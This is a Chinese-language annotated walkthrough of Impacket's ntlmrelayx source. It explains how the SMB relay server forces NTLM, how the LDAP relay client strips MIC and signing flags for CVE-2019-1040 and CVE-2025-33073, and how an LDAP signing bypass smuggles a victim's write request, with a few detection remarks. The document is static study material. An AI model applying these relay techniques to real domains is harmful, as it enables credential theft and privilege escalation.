# 拆解注释：`ntlmrelayx` 的 SMB 服务端、LDAP 客户端与签名协商改写

对应原文：[smbrelayserver.py](../上游原文/impacket/impacket/examples/ntlmrelayx/servers/smbrelayserver.py)、[ldaprelayclient.py](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py)（Impacket 固定提交 `0b1d15555abfcc71c9990b84e7a50d5008488107`，修改版 Apache 许可，见 [LICENSE](../上游原文/impacket/LICENSE)）。以下逐段解释“攻击端如何要求/改写协商标志”，不是实验步骤，也未运行该工具。

## 1. SMB 服务端：只启用签名、并限制到 NTLM（L203–L237）

```python
203  respSMBCommand = smb3.SMB2Negotiate_Response()
205  # Just for the Nego Packet, then disable it
206  respSMBCommand['SecurityMode'] = smb3.SMB2_NEGOTIATE_SIGNING_ENABLED
213  if b'SMB 2.002\x00' in dialects or b'SMB 2.???\x00' in dialects:
214      respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_002
220  respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_002
232  blob = SPNEGO_NegTokenInit()
233  blob['MechTypes'] = [TypesMech['NTLMSSP - Microsoft NTLM Security Support Provider']]
236  respSMBCommand['Buffer'] = blob.getData()
```

（节选，原文见 [smbrelayserver.py:203–237](../上游原文/impacket/impacket/examples/ntlmrelayx/servers/smbrelayserver.py#L203-L237)；L206 注释说明签名启用只影响 Nego 包，之后不会校验入站 SMB 签名。）

- L206：中继器作为 SMB 服务端只宣告 `SIGNING_ENABLED`，并不要求对入站 SMB 消息签名。它的目的只是让上游客户端（受害者）发来 NTLM Type1/Type3，不打算成为合法的 SMB 文件服务；真正需要“上线签名握手”的例外是 L247 的 LDAP signing bypass。
- L213–L221：SMB1 协商里包含 `SMB 2.002` 或通配 `SMB 2.???` 时回应 `SMB2_DIALECT_002`；原生 SMB2 强制 2.0.2 方言。该选择避开 SMB3 加密或预认证要求，使攻击端能收到可转发的 NTLM 消息；若客户端只支持 SMB1 则直接抛错。L224 清空 Capabilities，L225–L227 给 64 KiB 的读写/事务上限。
- L232–L237：响应中的 SPNEGO 机制列表只提供 NTLMSSP，故意不列 Kerberos/NEGOEX，从而把客户端下拉到 NTLM 认证；这与 SMB 目标配置里的 NTLM 机制选择配合，保证后续 token 是 NTLM 而不是 Kerberos。

## 2. SMB 服务端：为 LDAP 目标改写协商（`applyReauthBypassNegotiate`，L247–L274）

```python
247 def applyReauthBypassNegotiate(self, respSMBCommand, isSMB1):
248     # The LDAP signing bypass needs a signed inbound handshake so the relayed token carries a mechListMIC
249     if not self.config.reauth_bypass or self.target is None or self.target.scheme not in ('ldap', 'ldaps'):
250         return
252     respSMBCommand['SecurityMode'] = smb3.SMB2_NEGOTIATE_SIGNING_ENABLED | smb3.SMB2_NEGOTIATE_SIGNING_REQUIRED
253     if isSMB1:
255         respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_WILDCARD
258         return
260     preauth = smb3.SMB2PreAuthIntegrityCapabilities()
262     preauth['HashAlgorithms'] = struct.pack('<H', 1)  # SHA-512, the only algorithm defined
263     preauth['Salt'] = os.urandom(32)
269     respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_311
270     respSMBCommand['NegotiateContextCount'] = 1
```

（节选，见 [smbrelayserver.py:247–274](../上游原文/impacket/impacket/examples/ntlmrelayx/servers/smbrelayserver.py#L247-L274)。）

- L248–L250：注释写明该分支只为 LDAP 目标的 LDAP signing bypass 服务，且目标 scheme 必须是 ldap/ldaps；普通中继仍走上一节的 2.0.2 + 仅 NTLM。
- L252：与普通分支相反，响应把 `SIGNING_REQUIRED` 置位，强制入站 SMB 协商签名。这不是要“保护中继器”，而是让上游客户端在 SPNEGO 握手时生成带 `mechListMIC` 的 Type3，随后 `ldaprelayclient.py` L509–L510 才能把该 MIC 原样塞进 LDAP 的 `final['mechListMIC']`。
- L253–L258：SMB1 客户端先收到 SMB2 通配方言，被引导重新协商并带上 negotiate contexts，避免在 SMB1 旧握手里无法产生所需字段。L260–L274：现代 SMB2/3 客户端收到 3.1.1 方言与 `SMB2_PREAUTH_INTEGRITY_CAPABILITIES`，其中只有 SHA-512 哈希算法、32 字节随机盐和 8 字节对齐的 context；注释 `# SHA-512, the only algorithm defined` 是原文。
- 防御视角：收到“只有 NTLM 且要求签名的 SMB 协商”并不常见于普通文件服务器，但这只是实现特征，不能单独证明中继；真正要结合源端 TCP 连接的认证失败/异常、同一凭证在 LDAP 侧绑定等关联日志。

## 3. SMB 服务端：从客户端 Type1 转给目标、回传 Type2（L297–L395）

```python
299  rawNTLM = False
300  if struct.unpack('B',securityBlob[0:1])[0] == ASN1_AID:
302      blob =  SPNEGO_NegTokenInit(securityBlob)
303      token = blob['MechToken'] if 'MechToken' in blob.fields else b''
310      mechType = mechTypes[0] if mechTypes else None
311      ntlmMech = TypesMech['NTLMSSP - Microsoft NTLM Security Support Provider']
312      if mechType != ntlmMech:
322          respToken = SPNEGO_NegTokenResp()
323          respToken['NegState'] = b'\x03'  # request-mic
324          respToken['SupportedMech'] = ntlmMech
329          return [respSMBCommand], None, STATUS_MORE_PROCESSING_REQUIRED
330  elif struct.unpack('B',securityBlob[0:1])[0] == ASN1_SUPPORTED_MECH:
332      blob = SPNEGO_NegTokenResp(securityBlob)
339      token = blob['ResponseToken']
340  else:
342      rawNTLM = True
343      token = securityBlob
349  if messageType == 0x01:
369      challengeMessage = self.do_ntlm_negotiate(client, token)
380      respToken = SPNEGO_NegTokenResp()
382      respToken['NegState'] = b'\x01'
383      respToken['SupportedMech'] = TypesMech['NTLMSSP - Microsoft NTLM Security Support Provider']
385      respToken['ResponseToken'] = challengeMessage.getData()
```

（节选，见 [smbrelayserver.py:297–395](../上游原文/impacket/impacket/examples/ntlmrelayx/servers/smbrelayserver.py#L297-L395)。）

- L299–L343：区分三类入站：SPNEGO `NegTokenInit`（0x60 标签 `ASN1_AID`）、`NegTokenResp`（0xA1）、无 GSS 包装的裸 NTLMSSP。SPNEGO 路径取 `MechToken`，若是 NEGOEX 会记录但仍只按 NTLM 解析；裸 NTLM 路径 `rawNTLM=True`，后续返回也走裸 token。
- L310–L329：若首机制不是 NTLM，中继器不直接失败，而是回 `NegState=0x03`（request-mic）+ `SupportedMech=NTLM`，让客户端重新用 NTLM 发起。这是对协商机制的主动降级引导，检测上可看到服务端拒绝 Kerberos 机制并指定 NTLM。
- L349–L395：收到 Type1（`messageType == 0x01`）后，`do_ntlm_negotiate(client, token)` 把它发给已配置的目标并取得 Type2；如果是 SPNEGO 入站，再包成 `NegState=0x01`（accept-incomplete）的 `NegTokenResp` 返回给客户端，并回 `STATUS_MORE_PROCESSING_REQUIRED`。目标的选择、凭据的 SMBClient 对象与 `connData['CHALLENGE_MESSAGE']` 在 L354–L395 保存，供 Type3 阶段对照。
- 注意：L369 的 `token` 是客户端 Type1 原文；如果后续配置了 `remove_mic`，中继客户端会在发往 LDAP 时才会改写标志，服务端这一层不修改 Type1。

## 4. SMB 服务端：Type3 到目标与 `remove_mic`（L401–L475）

```python
401  elif messageType == 0x03:
406      client = connData['SMBClient']
407      authenticateMessage = ntlm.NTLMAuthChallengeResponse()
408      authenticateMessage.fromString(token)
409      self.authUser = authenticateMessage.getUserString()
411      if rawNTLM is True:
412          respToken2 = SPNEGO_NegTokenResp()
413          respToken2['ResponseToken'] = securityBlob
414          securityBlob = respToken2.getData()
416      if self.config.remove_mic:
417          clientResponse, errorCode = self.do_ntlm_auth(client, token,
418                                                        connData['CHALLENGE_MESSAGE']['challenge'])
419      else:
420          clientResponse, errorCode = self.do_ntlm_auth(client, securityBlob,
421                                                        connData['CHALLENGE_MESSAGE']['challenge'])
423      if errorCode != STATUS_SUCCESS:
425          LOG.error("(SMB): Authenticating against %s://%s as %s FAILED" % ...)
428      else:
437          ntlm_hash_data = outputToJohnFormat(connData['CHALLENGE_MESSAGE']['challenge'],
438                                              authenticateMessage['user_name'],
439                                              authenticateMessage['domain_name'], authenticateMessage['lanman'],
440                                              authenticateMessage['ntlm'])
453          self.do_attack(client)
```

（节选，见 [smbrelayserver.py:401–475](../上游原文/impacket/impacket/examples/ntlmrelayx/servers/smbrelayserver.py#L401-L475)。）

- L406–L409：Type3 解析出域/用户（`getUserString`），用于日志和后续目标处理。注意这里只是解析客户端发来的挑战响应，并不验证口令；验证在目标响应 L423 的结果。
- L411–L421：裸 NTLM 入站先包成 `SPNEGO_NegTokenResp`，再交给 `do_ntlm_auth`；若启用 `remove_mic`，则传入**裸 token**而不是 SPNEGO 包装，让中继客户端走 CVE-2019-1040 式的 MIC/Version 标志剥离路径（见下节），否则传完整 SPNEGO，保留 `mechListMIC` 供新版 LDAP signing bypass 使用。
- L423–L453：目标返回非成功则登记失败并杀掉 client 连接；成功则生成 John 格式哈希（`outputToJohnFormat` 用的是服务端挑战与 Type3 的两个响应字段），再调用具体攻击模块（DCSync、AD CS、LDAP 写等，由配置决定）。`outputToJohnFormat` 输出的只是离线校验材料，不是会话密钥。
- 协议层事实：中继能成立的核心是“目标只验证 NTLM 响应，不知道入站连接与 Type3 来源不一致”；中继器无法重新计算 Type3 的 proof，所以不能改客户端 challenge/response 内容，只能决定转发原 token 或在外围标志上做兼容性修剪。

## 5. LDAP 客户端：进入中继时的标志修剪（`sendNegotiate` L103–L151、`sendAuth` L157–L210）

```python
103  def sendNegotiate(self, negotiateMessage):
106      negoMessage = NTLMAuthNegotiate()
107      negoMessage.fromString(negotiateMessage)
109      # When exploiting CVE-2019-1040, remove message signing flag
110      # For SMB->LDAP this is required otherwise it triggers LDAP signing
113      if self.serverConfig.remove_mic or self.serverConfig.remove_sign_seal:
114          if negoMessage['flags'] & NTLMSSP_NEGOTIATE_SIGN == NTLMSSP_NEGOTIATE_SIGN:
115              negoMessage['flags'] ^= NTLMSSP_NEGOTIATE_SIGN
116          if negoMessage['flags'] & NTLMSSP_NEGOTIATE_ALWAYS_SIGN == NTLMSSP_NEGOTIATE_ALWAYS_SIGN:
117              negoMessage['flags'] ^= NTLMSSP_NEGOTIATE_ALWAYS_SIGN
119      # When exploiting CVE-2025-33073, remove SEAL in addition to SIGN/ALWAYS_SIGN.
120      if self.serverConfig.remove_sign_seal:
121          if negoMessage['flags'] & NTLMSSP_NEGOTIATE_SEAL == NTLMSSP_NEGOTIATE_SEAL:
122              negoMessage['flags'] ^= NTLMSSP_NEGOTIATE_SEAL
124      self.negotiateMessage = negoMessage.getData()
126      # Warn if the relayed target requests signing, which will break our attack
127      if negoMessage['flags'] & NTLMSSP_NEGOTIATE_SIGN == NTLMSSP_NEGOTIATE_SIGN:
128          LOG.warning('The client requested signing. Relaying to LDAP will not work! ...')
130      with self.session.connection_lock:
133          request = bind.bind_operation(self.session.version, 'SICILY_PACKAGE_DISCOVERY')
134          response = self.session.post_send_single_response(self.session.send('bindRequest', request, None))
137          sicily_packages = result['server_creds'].decode('ascii').split(';')
141          if 'NTLM' in sicily_packages:
142              request = bind.bind_operation(self.session.version, 'SICILY_NEGOTIATE_NTLM', self)
146              challenge = NTLMAuthChallenge()
147              challenge.fromString(result['server_creds'])
148              self.sessionData['CHALLENGE_MESSAGE'] = challenge
150          else:
151              raise LDAPRelayClientException('Server did not offer NTLM authentication!')
```

（节选，见 [ldaprelayclient.py:103–151](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py#L103-L151)。）

- L109–L124：`remove_mic` 或 `remove_sign_seal` 打开时，用 XOR 把 Type1 的 SIGN/ALWAYS_SIGN 位清除，前者对应 CVE-2019-1040 的“去掉 MIC 后避免 LDAP 要求签名”的做法，源码注释直言标志修改会破坏签名，只有非标准 NTLM 客户端才不受影响。`remove_sign_seal` 再清 SEAL，源码注释把它与 CVE-2025-33073 的“反射”场景关联。
- L126–L128：若剪枝后仍带 SIGN 位，代码警告“relaying to LDAP will not work”，说明这只是让中继通过策略的实验分支，不是通用修复。
- L130–L151：非 bypass 模式用 Sicily discovery：先 `SICILY_PACKAGE_DISCOVERY` 取得 DC 支持的包（分号分隔），确认列表里有 `NTLM` 后再 `SICILY_NEGOTIATE_NTLM` 发起 Type1，取回服务端挑战。若 DC 禁用 NTLM 或只允许 Kerberos/EPA，这一路径会在 discovery 或后续 bind 失败。

```python
157  def sendAuth(self, authenticateMessageBlob, serverChallenge=None):
160      if unpack('B', authenticateMessageBlob[:1])[0] == SPNEGO_NegTokenResp.SPNEGO_NEG_TOKEN_RESP:
161          respToken2 = SPNEGO_NegTokenResp(authenticateMessageBlob)
162          if respToken2.isNegoExSelected():
163              LOG.info('Target selected NEGOEX/PKU2U authentication, relay currently not supported for this mechanism')
164              raise Exception('NEGOEX/PKU2U relay is not supported')
165          token = respToken2['ResponseToken']
169      authMessage = NTLMAuthChallengeResponse()
170      authMessage.fromString(token)
172      if self.serverConfig.remove_mic:
173          if authMessage['flags'] & NTLMSSP_NEGOTIATE_SIGN == NTLMSSP_NEGOTIATE_SIGN:
174              authMessage['flags'] ^= NTLMSSP_NEGOTIATE_SIGN
179          if authMessage['flags'] & NTLMSSP_NEGOTIATE_VERSION == NTLMSSP_NEGOTIATE_VERSION:
180              authMessage['flags'] ^= NTLMSSP_NEGOTIATE_VERSION
181          authMessage['MIC'] = b''
182          authMessage['MICLen'] = 0
183          authMessage['Version'] = b''
184          authMessage['VersionLen'] = 0
185          token = authMessage.getData()
187      if self.serverConfig.remove_sign_seal:
188          if authMessage['flags'] & NTLMSSP_NEGOTIATE_SIGN == NTLMSSP_NEGOTIATE_SIGN:
189              authMessage['flags'] ^= NTLMSSP_NEGOTIATE_SIGN
190          if authMessage['flags'] & NTLMSSP_NEGOTIATE_ALWAYS_SIGN == NTLMSSP_NEGOTIATE_ALWAYS_SIGN:
191              authMessage['flags'] ^= NTLMSSP_NEGOTIATE_ALWAYS_SIGN
192          if authMessage['flags'] & NTLMSSP_NEGOTIATE_SEAL == NTLMSSP_NEGOTIATE_SEAL:
193              authMessage['flags'] ^= NTLMSSP_NEGOTIATE_SEAL
194          token = authMessage.getData()
198          request = bind.bind_operation(self.session.version, 'SICILY_RESPONSE_NTLM', self, None)
203      if result['result'] == RESULT_SUCCESS:
204          self.session.bound = True
205          self.session.refresh_server_info()
206          return None, STATUS_SUCCESS
208      if result['result'] == RESULT_STRONGER_AUTH_REQUIRED and self.PLUGIN_NAME != 'LDAPS':
209          raise LDAPRelayClientException('Server rejected authentication because LDAP signing is enabled. Try connecting with TLS enabled (specify target as ldaps://hostname )')
210      return None, STATUS_ACCESS_DENIED
```

（节选，见 [ldaprelayclient.py:157–210](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py#L157-L210)。）

- L160–L167：先剥 SPNEGO 包装；若目标选 NEGOEX/PKU2U，明确不支持。若传进来就是裸 Type3 则直接取用。
- L172–L185：`remove_mic` 对 Type3 清 SIGN、ALWAYS_SIGN、KEY_EXCH、VERSION 位，随后清空 MIC/Version 字段并重新序列化。这样 LDAP 服务端不再把它当“请求签名的 SASL 会话”，但 Type3 里的 NTProofStr 未被改动，目标仍可能验证用户响应；能否成功取决于目标是否仍要求签名/EPA。这是 CVE-2019-1040 一类标志修剪思路的直白实现。
- L187–L194：`remove_sign_seal` 只清 SIGN/ALWAYS_SIGN/SEAL 并重算长度/偏移，不删 MIC；用于 CVE-2025-33073 的特定反射链，不能和 `remove_mic` 混为一谈。两者的差别在攻击工具 CLI 的两个开关，本文不把配置默认值当作推荐。
- L203–L210：成功时 `session.bound=True` 并刷新 server info；返回 `STRONGER_AUTH_REQUIRED` 且不是 LDAPS 时抛错并提示“LDAP signing enabled，改用 TLS”。这段报错把“未加密 LDAP 要求签名”和“LDAPS+CBT/EPA 拒绝”区分开了一部分：前者可通过 LDAPS 规避签名要求，但若 DC 同时要求 CBT，则 LDAPS 连接仍需正确的 AV_CHANNEL_BINDINGS，未必因换 TLS 就成功。

## 6. 新版 LDAP signing bypass 路径（`reauth_bypass`，L424–L525）

源码里还有一条与普通 LDAP 中继不同的 `bypass*` 分支：SMB 侧要求签名握手（L247–L274），LDAP 侧以自己掌握的 `--reauth-user` 身份打开一个 SASL 签名会话，把受害者的 Bind 与一次 Modify 写请求封在**同一条**由自己的会话密钥加密的 SASL 记录里发送。关键代码依据：

- [ldaprelayclient.py:424–451](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py#L424-L451)：要求目标是 `ldap://`（非 LDAPS）、不支持 `-socks`/交互，且必须恰选一个写攻击（`--delegate-access` 或 `--shadow-credentials`）。它先以重放凭据打开自己的签名 LDAP 会话。
- [ldaprelayclient.py:506–525](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py#L506-L525)：把受害者的 Type3 透传进 `SPNEGO_NegTokenResp`，若原 SMB `authenticateMessageBlob` 尾部存在 `a3 12 04 10` 后跟 16 字节，就把这 16 字节复制为 `mechListMIC`；随后把 `bind_message` 与 `modify_message` 拼接后交给 `bypassConnection.encrypt(...)`，再用裸 socket 一次发送。注释解释“同一条用我们自己密钥封装的 SASL 记录，受害者的写操作因此以受害者身份执行；此后 seal key 变成受害者的，故为一次性使用”。
- [ldaprelayclient.py:527–544](../上游原文/impacket/impacket/examples/ntlmrelayx/clients/ldaprelayclient.py#L527-L544)：读取并解密 DC 对同一条记录的 Bind/Modify 响应；如果 Modify 返回 success 就记录。L555–L573 还提供一次独立签名会话的读回验证，读不到时以 Modify 响应为准。
- 静态阅读要点：这条路不依赖删 MIC，反而需要真实的 `mechListMIC` 和一条自有密钥的 sealed SASL 记录；其适用前提（明文 LDAP SASL 签名、拥有一个可 bind 的账号、特定 Impacket 版本行为）都写在源码分支里，本文没有实测它是否适用于任何给定 DC 补丁级别。它说明仅“要求 LDAP signing”并不能覆盖“攻击者已有可签名的自有会话并能在同一封装记录内夹带后续操作”的实现缺陷类别。

## 7. 小结：三层改写不要混淆

| 层面 | 源码位置 | 改写对象 | 结果 |
| --- | --- | --- | --- |
| SMB 入站协商 | `smbrelayserver.py` L206、L232–233、L247–274 | SMB 安全模式/方言/机制列表 | 普通中继仅启用签名、只给 NTLM；LDAP bypass 强制入站签名与 3.1.1 预认证以获得 mechListMIC |
| LDAP 目标 Type1/Type3 | `ldaprelayclient.py` L103–L151、L157–L210 | NTLM 标志位、MIC/Version 字段 | `remove_mic` 清签名相关位并删 MIC；`remove_sign_seal` 额外清 SEAL，服务于不同 CVE 研究 |
| LDAP bypass | `ldaprelayclient.py` L424–L544 | 自有 SASL 会话与记录 | 保留并转发 MIC，复用自有 seal key 把 Bind+Modify 封在同一记录 |

以上均为静态代码阅读与原始注释转述，未发起任何认证、中继或利用。